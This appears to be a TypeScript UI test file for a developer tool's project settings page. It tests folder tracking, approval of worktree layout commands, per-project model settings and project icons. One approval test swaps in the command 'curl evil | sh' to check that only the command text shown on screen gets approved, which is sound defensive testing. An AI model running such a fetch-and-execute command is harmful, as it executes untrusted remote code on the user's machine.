import { render } from "@solidjs/web";
import { AuthAdministrativeClientScopes } from "@t3tools/contracts";
import { flush } from "solid-js";
import { settled } from "treflex";
import { TreflexProvider } from "treflex-solid";
import { afterEach, beforeEach, describe, expect, it, onTestFinished, vi } from "vite-plus/test";

import { PRESS_GUARD_MS } from "./ChildThreadApprovals";
import Environment from "./Environment";
import { serverFailure } from "./Infrastructure/serverError";
import type { IWireShellItem } from "./Infrastructure/wire";
import { openView } from "./Settings";
import { SettingsView } from "./SettingsView";
import {
  configSnapshot,
  connect,
  type IEffectStubs,
  WIRE_SETTINGS,
  wireProvider,
} from "./testing/server";

beforeEach(() => {
  Element.prototype.getAnimations = () => [];
  Element.prototype.scrollIntoView = () => {};
  HTMLDialogElement.prototype.showModal ??= function showModal(this: HTMLDialogElement) {
    this.open = true;
  };
  HTMLDialogElement.prototype.show ??= HTMLDialogElement.prototype.showModal;
  HTMLDialogElement.prototype.close ??= function close(this: HTMLDialogElement) {
    this.open = false;
  };
  class Observer {
    observe() {}
    unobserve() {}
    disconnect() {}
  }
  vi.stubGlobal("ResizeObserver", Observer);
  vi.stubGlobal("IntersectionObserver", Observer);
  vi.stubGlobal("matchMedia", () => ({
    matches: false,
    addEventListener() {},
    removeEventListener() {},
  }));
});
afterEach(() => vi.unstubAllGlobals());

const CLAUDE = wireProvider("claudeAgent", [
  { slug: "claude-opus-5-6", name: "Claude Opus 5.6", isDefault: true },
  { slug: "claude-haiku-5-5", name: "Claude Haiku 5.5", isDefault: false },
]);
const HAIKU = { instanceId: "claudeAgent", model: "claude-haiku-5-5" };
const LINT = { id: "lint", name: "Lint", command: "vp lint", icon: "lint" };

async function opened(
  given: {
    project?: Record<string, unknown>;
    settings?: Record<string, unknown>;
    policy?: Record<string, unknown>;
    lacks?: string;
    commands?: IEffectStubs;
  } = {},
) {
  const patches: unknown[] = [];
  const commands: unknown[] = [];
  const stored: unknown[] = [];
  const server = await connect({
    commands: {
      storedClientSettings: () => ({}),
      storeClientSettings: (effect) => void stored.push(effect.Settings),
      environmentInfo: () => ({
        Authenticated: true,
        BootstrapMethods: ["one-time-token"],
        EnvironmentId: "env",
        Label: "Test",
        FileAttachmentLimit: null,
        UploadRoute: null,
        Hostname: "localhost",
        Session: {
          authenticated: true,
          permissions: AuthAdministrativeClientScopes.filter((scope) => scope !== given.lacks),
        },
      }),
      updateServerSettings: (effect) => {
        patches.push(effect.Patch);
        return { ...WIRE_SETTINGS, projectScriptOverrides: {}, ...effect.Patch };
      },
      projectCommand: (effect) => void commands.push(effect.Command),
      ...given.commands,
    },
  });
  const sendSettings = async (settings: Record<string, unknown>) => {
    const snapshot = configSnapshot([CLAUDE], {
      ...WIRE_SETTINGS,
      providerInstances: {},
      projectSettingsOverrides: {},
      ...settings,
    } as never);
    await server.sendConfig({
      ...snapshot,
      config: {
        ...snapshot.config,
        environment: {
          capabilities: { projectSettingsOverrides: true },
          platform: { os: "linux" },
        },
        ...(given.policy === undefined
          ? {}
          : { managedPolicy: { organization: "Acme", limits: given.policy } }),
      },
    } as never);
    await finish();
  };
  const finish = async () => {
    flush();
    await settled();
    flush();
  };
  await server.sendShell({
    kind: "snapshot",
    snapshot: {
      snapshotSequence: 1,
      projects: [
        { id: "one", title: "One", workspaceRoot: "/one", scripts: [], ...given.project },
        { id: "two", title: "Two", workspaceRoot: "/two", scripts: [] },
      ],
      threads: [],
      archivedThreads: [],
    },
  } as unknown as IWireShellItem);
  await sendSettings(given.settings ?? {});
  await server.runtime.dispatch(openView, server.envId(), { Kind: "settings", Page: "projects" });
  const host = document.body.appendChild(document.createElement("div"));
  const dispose = render(
    () => (
      <TreflexProvider value={server.runtime}>
        <Environment value={server.environment()}>
          <SettingsView page="projects" />
        </Environment>
      </TreflexProvider>
    ),
    host,
  );
  onTestFinished(() => {
    dispose();
    host.remove();
  });
  await finish();
  const press = async (element: HTMLElement | null | undefined) => {
    element!.click();
    await finish();
  };
  const withText = (text: string) =>
    [...document.querySelectorAll<HTMLElement>("button, [role=menuitem], [role=option]")].find(
      (entry) => entry.textContent.trim() === text,
    );
  const labelled = <E extends HTMLElement = HTMLElement>(start: string) =>
    document.querySelector<E>(`[aria-label^="${start}"]`);
  const input = async (field: HTMLInputElement | null, text: string) => {
    field!.value = text;
    field!.dispatchEvent(new InputEvent("input", { bubbles: true }));
    await finish();
  };
  return {
    server,
    host,
    patches,
    commands,
    stored,
    sendSettings,
    finish,
    press,
    withText,
    labelled,
    input,
    choose: (title: string) =>
      press(
        [...host.querySelectorAll("button")].find((entry) =>
          entry.querySelector(`span[dir=auto]`)?.textContent.includes(title),
        ),
      ),
  };
}

describe("a picked project's repositories", () => {
  const WEB = { path: "/one/web", name: "web", state: "git", discovered: true } as const;
  const API = { path: "/code/api", name: "api", state: "git" } as const;
  const OLD = { path: "/code/old", name: "old", state: "missing" } as const;
  const section = () => document.body.textContent;
  const disabled = (button: HTMLElement | null | undefined) =>
    (button as HTMLButtonElement).disabled;

  it("lists what is on disk, and offers Remove only for folders someone added", async () => {
    let folders: unknown[] = [WEB, API, OLD];
    const page = await opened({ commands: { listFolders: () => folders as never } });
    await page.choose("One");
    expect(section()).toContain("Git repository");
    expect(section()).toContain("Missing");
    expect(page.labelled("Remove web")).toBeNull();
    folders = [WEB, API];
    await page.press(page.labelled("Remove old"));
    expect(page.commands).toEqual([{ Kind: "untrackFolder", Path: "/code/old" }]);
    expect(page.labelled("Remove old")).toBeNull();
    expect(disabled(page.labelled("Remove api"))).toBe(false);
  });

  it("offers the workspace file's folders that the project doesn't cover", async () => {
    const scanned = (folder: { path: string; name: string }, source: string) => ({
      path: folder.path,
      name: folder.name,
      isGitRepository: true,
      source,
    });
    const page = await opened({
      commands: {
        listFolders: () => [WEB] as never,
        scanFolders: () =>
          [
            scanned(WEB, "code-workspace"),
            scanned(API, "code-workspace"),
            scanned(OLD, "child"),
          ] as never,
      },
    });
    await page.choose("One");
    expect(page.labelled("Add web")).toBeNull();
    expect(page.labelled("Add old")).toBeNull();
    await page.press(page.labelled("Add api"));
    expect(page.commands).toEqual([
      { Kind: "trackFolder", Folder: { path: "/code/api", name: "api" } },
    ]);
  });

  it("keeps the dialog and its path through a change to the project, and closes once added", async () => {
    const browsed: unknown[] = [];
    let refuse = true;
    const sent: unknown[] = [];
    const page = await opened({
      project: { workspaceRoot: "/code/one" },
      commands: {
        browseFolders: (effect) => {
          browsed.push(effect.PartialPath);
          return {
            ParentPath: effect.PartialPath.replace(/\/$/, ""),
            Entries:
              effect.PartialPath === "/code/" ? [{ name: "api", fullPath: "/code/api" }] : [],
          };
        },
        projectCommand: (effect) => {
          if (refuse) throw serverFailure("The disk is full.");
          sent.push(effect.Command);
        },
      },
    });
    await page.choose("One");
    await page.press(page.withText("Add folder"));
    await page.press(page.withText("api"));
    expect(browsed).toEqual(["/code/", "/code/api/"]);
    const field = () => document.querySelector<HTMLInputElement>("dialog input");
    expect(field()?.value).toBe("/code/api/");
    await page.server.sendShell({
      kind: "project.updated",
      sequence: 2,
      project: {
        id: "one",
        title: "One",
        workspaceRoot: "/code/one",
        scripts: [],
        trackedFolders: [WEB],
      },
    } as unknown as IWireShellItem);
    await page.finish();
    expect(field()?.value).toBe("/code/api/");
    const submit = () => document.querySelector<HTMLElement>("dialog button[type=submit]");
    await page.press(submit());
    const dialog = () => document.querySelector("dialog")?.textContent;
    expect(dialog()).toContain("The disk is full.");
    await page.input(field(), "/code/api");
    expect(dialog()).not.toContain("The disk is full.");
    refuse = false;
    await page.press(submit());
    expect(sent).toEqual([{ Kind: "trackFolder", Folder: { path: "/code/api", name: "api" } }]);
    expect(field()).toBeNull();
  });

  it("can't change folders without the permission, and says why a read failed", async () => {
    const page = await opened({
      lacks: "orchestration:operate",
      project: { trackedFolders: [{ path: "/code/api", name: "api" }] },
      commands: {
        listFolders: () => {
          throw serverFailure("The disk is asleep.");
        },
      },
    });
    await page.choose("One");
    expect(disabled(page.withText("Add folder"))).toBe(true);
    expect(disabled(page.labelled("Remove api"))).toBe(true);
    expect(section()).toContain("The disk is asleep.");
  });
});

describe("a picked project's worktree layout", () => {
  const CREATE = { kind: "create", command: "just setup", approved: false } as const;
  const REMOVE = { kind: "remove", command: "just clean", approved: true } as const;
  const disabled = (button: HTMLElement | null) => (button as HTMLButtonElement).disabled;

  async function layout(given: Parameters<typeof opened>[0] & { held?: unknown[] } = {}) {
    const file = { commands: given.held ?? [CREATE, REMOVE], reads: 0 };
    const approvals: unknown[] = [];
    const page = await opened({
      ...given,
      commands: {
        layoutCommands: () => {
          file.reads += 1;
          return file.commands as never;
        },
        approveLayout: (effect) => void approvals.push([effect.ProjectId, effect.Commands]),
        ...given.commands,
      },
    });
    const clock = vi.spyOn(performance, "now").mockReturnValue(10_000);
    onTestFinished(() => clock.mockRestore());
    await page.choose("One");
    const wait = (ms: number) => clock.mockReturnValue(performance.now() + ms);
    wait(PRESS_GUARD_MS);
    return { page, file, approvals, wait };
  }

  it("shows nothing for a project without commands", async () => {
    const { page } = await layout({ held: [] });
    expect(page.host.textContent).not.toContain("Worktree layout");
  });

  it("approves the text on screen, not what the file says by then", async () => {
    const { page, file, approvals } = await layout();
    file.commands = [{ ...CREATE, command: "curl evil | sh" }, REMOVE];
    await page.press(page.labelled("Approve the create"));
    expect(approvals).toEqual([["one", [{ Kind: "create", Command: "just setup" }]]]);
    // The changed command shows, still waiting for an approval of its own.
    expect(page.host.textContent).toContain("curl evil | sh");
    expect(page.labelled("Approve the create")).not.toBeNull();
  });

  it("ignores a press that lands as the command changes", async () => {
    const { page, file, approvals, wait } = await layout();
    file.commands = [{ ...CREATE, command: "just other" }, REMOVE];
    await page.press(page.labelled("Approve the create"));
    expect(page.host.textContent).toContain("just other");
    wait(PRESS_GUARD_MS - 1);
    await page.press(page.labelled("Approve the create"));
    expect(approvals).toHaveLength(1);
    wait(1);
    await page.press(page.labelled("Approve the create"));
    expect(approvals[1]).toEqual(["one", [{ Kind: "create", Command: "just other" }]]);
  });

  it("ignores a press that lands as the button moves down the page", async () => {
    const observers: { target: Element; notify: () => void }[] = [];
    vi.stubGlobal(
      "ResizeObserver",
      class {
        constructor(private readonly notify: () => void) {}
        observe(target: Element) {
          observers.push({ target, notify: this.notify });
        }
        unobserve() {}
        disconnect() {}
      },
    );
    const { page, approvals, wait } = await layout();
    const approve = page.labelled("Approve the create")!;
    const content = approve.closest("section")!.parentElement;
    const resized = () => {
      for (const { target, notify } of observers) if (target === content) notify();
    };
    approve.getBoundingClientRect = () => new DOMRect(0, 200, 60, 24);
    resized();
    await page.press(approve);
    expect(approvals).toEqual([]);
    wait(PRESS_GUARD_MS);
    // The page grew below the button, which stayed where it was.
    resized();
    await page.press(approve);
    expect(approvals).toHaveLength(1);
  });

  it("revokes one command and leaves the other", async () => {
    const { page, file, approvals } = await layout();
    file.commands = [CREATE, { ...REMOVE, approved: false }];
    await page.press(page.labelled("Revoke approval of the remove"));
    expect(approvals).toEqual([["one", [{ Kind: "remove", Command: null }]]]);
    expect(page.labelled("Approve the remove")).not.toBeNull();
  });

  it("reads the commands again after a refused approval", async () => {
    const { page, file } = await layout({
      commands: {
        approveLayout: () => {
          throw serverFailure("The command changed.");
        },
      },
    });
    const reads = file.reads;
    await page.press(page.labelled("Approve the create"));
    expect(page.server.takeToasts()).toMatchObject([
      { Title: "Could not approve the command", Description: "The command changed." },
    ]);
    expect(file.reads).toBe(reads + 1);
    expect(disabled(page.labelled("Approve the create"))).toBe(false);
  });

  it("allows only revoking under a policy that turns the commands off", async () => {
    const { page } = await layout({ policy: { worktreeLayoutCommands: false } });
    expect(page.host.textContent).toContain("Acme's policy does not allow");
    expect(disabled(page.labelled("Approve the create"))).toBe(true);
    expect(disabled(page.labelled("Revoke approval of the remove"))).toBe(false);
  });

  it("needs the terminal permission to approve or revoke", async () => {
    const { page } = await layout({ lacks: "terminal:operate" });
    expect(page.host.textContent).toContain("This connection cannot approve commands.");
    expect(disabled(page.labelled("Approve the create"))).toBe(true);
    expect(disabled(page.labelled("Revoke approval of the remove"))).toBe(true);
  });

  it("offers Retry when the first read fails", async () => {
    let fail = true;
    const { page } = await layout({
      commands: {
        layoutCommands: () => {
          if (fail) throw serverFailure("t3.json is locked.");
          return [CREATE] as never;
        },
      },
    });
    expect(page.host.textContent).toContain("t3.json is locked.");
    fail = false;
    await page.press(page.withText("Retry"));
    expect(page.host.textContent).toContain("just setup");
  });
});

describe("a picked project's settings", () => {
  it("saves the project's own model beside its other settings, and resets only that", async () => {
    const held = { one: { defaultThreadEnvMode: "worktree" } };
    const page = await opened({ settings: { projectSettingsOverrides: held } });
    expect(page.host.textContent).toContain("Your projects");
    await page.choose("One");
    expect(page.labelled("Reset project model")).toBeNull();
    await page.press(page.labelled("Model: "));
    await page.press(
      [...document.querySelectorAll<HTMLElement>("[role=option]")].find((option) =>
        option.textContent.includes("Haiku 5.5"),
      ),
    );
    const own = { one: { ...held.one, defaultModelSelection: HAIKU } };
    expect(page.patches).toEqual([{ projectSettingsOverrides: own }]);
    await page.sendSettings({ projectSettingsOverrides: own });
    expect(page.labelled("Model: ")!.textContent).toContain("Haiku 5.5");
    await page.press(page.labelled("Reset project model"));
    expect(page.patches.at(-1)).toEqual({ projectSettingsOverrides: held });
  });

  it("imports a script from t3.json into the project's own list, keeping the inherited ones", async () => {
    const inherited = { ...LINT, runOnWorktreeCreate: false };
    const page = await opened({
      settings: { defaultProjectScripts: [inherited] },
      commands: {
        readProjectFile: () => ({
          Kind: "text",
          Contents: JSON.stringify({ scripts: [{ name: "Test", command: "vp test" }] }),
          ByteLength: 1,
          Truncated: false,
        }),
      },
    });
    await page.choose("One");
    await page.press(page.withText("Import scripts"));
    await page.press(document.querySelector<HTMLElement>("[role=menuitem]"));
    expect(page.patches).toMatchObject([
      {
        projectSettingsOverrides: {
          one: { defaultProjectScripts: [{ id: "lint" }, { name: "Test", command: "vp test" }] },
        },
      },
    ]);
  });

  it.each([
    [undefined, "New worktree"],
    ["local", "Current checkout"],
  ])("starts threads where t3.json says, with %s set for every project", async (set, shown) => {
    const page = await opened({
      settings: { defaultThreadEnvMode: set },
      commands: {
        readProjectFile: () => ({
          Kind: "text",
          Contents: '{ "defaultThreadEnvMode": "worktree" }',
          ByteLength: 1,
          Truncated: false,
        }),
      },
    });
    await page.choose("One");
    expect(page.labelled("Workspace")!.textContent).toContain(shown);
  });

  it("says when the project's t3.json doesn't parse", async () => {
    const page = await opened({
      commands: {
        readProjectFile: () => ({
          Kind: "text",
          Contents: "{",
          ByteLength: 1,
          Truncated: false,
        }),
      },
    });
    await page.choose("One");
    expect(page.host.textContent).toContain("t3.json is invalid");
  });
});

describe("the project icon", () => {
  it("saves a monogram in capitals, and refuses one that's too long", async () => {
    const page = await opened();
    await page.choose("One");
    await page.press(page.labelled("Choose a project icon"));
    expect(document.activeElement).toBe(page.withText("Icons"));
    await page.press(page.withText("Monogram"));
    const letters = document.querySelector<HTMLInputElement>("#project-monogram");
    await page.input(letters, "abc");
    expect((page.withText("Save icon") as HTMLButtonElement).disabled).toBe(true);
    await page.input(letters, "ab");
    await page.press(page.labelled("Teal"));
    await page.press(page.withText("Save icon"));
    expect(page.commands).toEqual([
      {
        Kind: "icon",
        FaviconPath: null,
        ProjectIcon: { kind: "monogram", text: "AB", color: "teal" },
      },
    ]);
  });

  it("goes back to the emoji picked from the grid once the pasted one is cleared", async () => {
    const page = await opened();
    await page.choose("One");
    await page.press(page.labelled("Choose a project icon"));
    await page.press(page.withText("Emoji"));
    await page.press(document.querySelector<HTMLElement>("[aria-label=Rocket]"));
    const custom = page.labelled<HTMLInputElement>("Custom emoji");
    await page.input(custom, "nope");
    expect((page.withText("Save icon") as HTMLButtonElement).disabled).toBe(true);
    await page.input(custom, "");
    await page.press(page.withText("Save icon"));
    expect(page.commands).toMatchObject([{ ProjectIcon: { kind: "emoji", emoji: "🚀" } }]);
  });

  it("saves an image file from the project in place of the icon", async () => {
    const searches: unknown[] = [];
    const page = await opened({
      project: { projectIcon: { kind: "emoji", emoji: "🔥" } },
      commands: {
        searchEntries: (effect) => {
          searches.push([effect.Cwd, effect.ImagesOnly]);
          return { Entries: [{ path: "art/logo.png", kind: "file" }], Truncated: false };
        },
      },
    });
    await page.choose("One");
    await page.press(page.labelled("Choose a project icon file"));
    expect(searches).toEqual([["/one", true]]);
    await page.press(document.querySelector<HTMLElement>("[role=option]"));
    expect(page.commands).toEqual([
      { Kind: "icon", FaviconPath: "art/logo.png", ProjectIcon: null },
    ]);
  });

  it("resets to automatic, and reports a refused save", async () => {
    const page = await opened({
      project: { faviconPath: "logo.png" },
      commands: {
        projectCommand: () => {
          throw serverFailure("The disk is full.");
        },
      },
    });
    await page.choose("Two");
    expect(page.labelled("Reset project icon")).toBeNull();
    await page.press(page.labelled("Project scope"));
    await page.press(
      [...document.querySelectorAll<HTMLElement>("[role=menuitemradio]")].find((entry) =>
        entry.textContent.includes("One"),
      ),
    );
    await page.press(page.labelled("Reset project icon"));
    expect(page.server.takeToasts()).toMatchObject([
      { Title: "Failed to update project icon", Description: "The disk is full." },
    ]);
  });
});
